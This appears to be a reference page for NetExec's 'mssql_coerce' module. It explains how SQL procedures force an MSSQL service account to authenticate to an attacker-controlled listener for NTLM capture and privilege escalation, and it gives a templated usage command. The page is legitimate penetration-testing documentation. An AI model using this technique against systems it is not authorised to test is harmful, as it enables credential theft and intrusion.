# `mssql_coerce`

> Execute SQL commands To interact with a specified LISTENER for coercion/exfiltration

<p class="nxc-badges"><span class="nxc-badge nb-cred">Any cred</span> <span class="nxc-badge nb-ph-privilege-escalation">Privesc</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have a valid credential (domain or local, non-admin) |
| **Phase** | :material-arrow-up-bold-box: Privilege escalation / abuse |
| **Protocols** | `mssql` |
| **Requires** | `sql-login`, `listener` |
| **Produces** | <span class="nxc-badge nb-prod-hot">NTLM capture</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **a SQL login, a listener you control (for coercion)**.

!!! tip "When to use it"

    SQL-based coercion of the service account's NTLM authentication.

!!! note "Opsec / footprint"

    Uses SQL procedures (e.g. xp_dirtree style UNC access) to make the SQL service account authenticate to LISTENER.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `LISTENER` | LISTENER for exploitation |
    | `L` | Alias for LISTENER |

## Usage

```bash
nxc mssql <target> -u <user> -p <pass> -M mssql_coerce -o LISTENER=<value>
```

Options: `LISTENER`, `L` — pass with `-o KEY=value`.

## See also

[`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/mssql_coerce.py` (80 lines)</small>
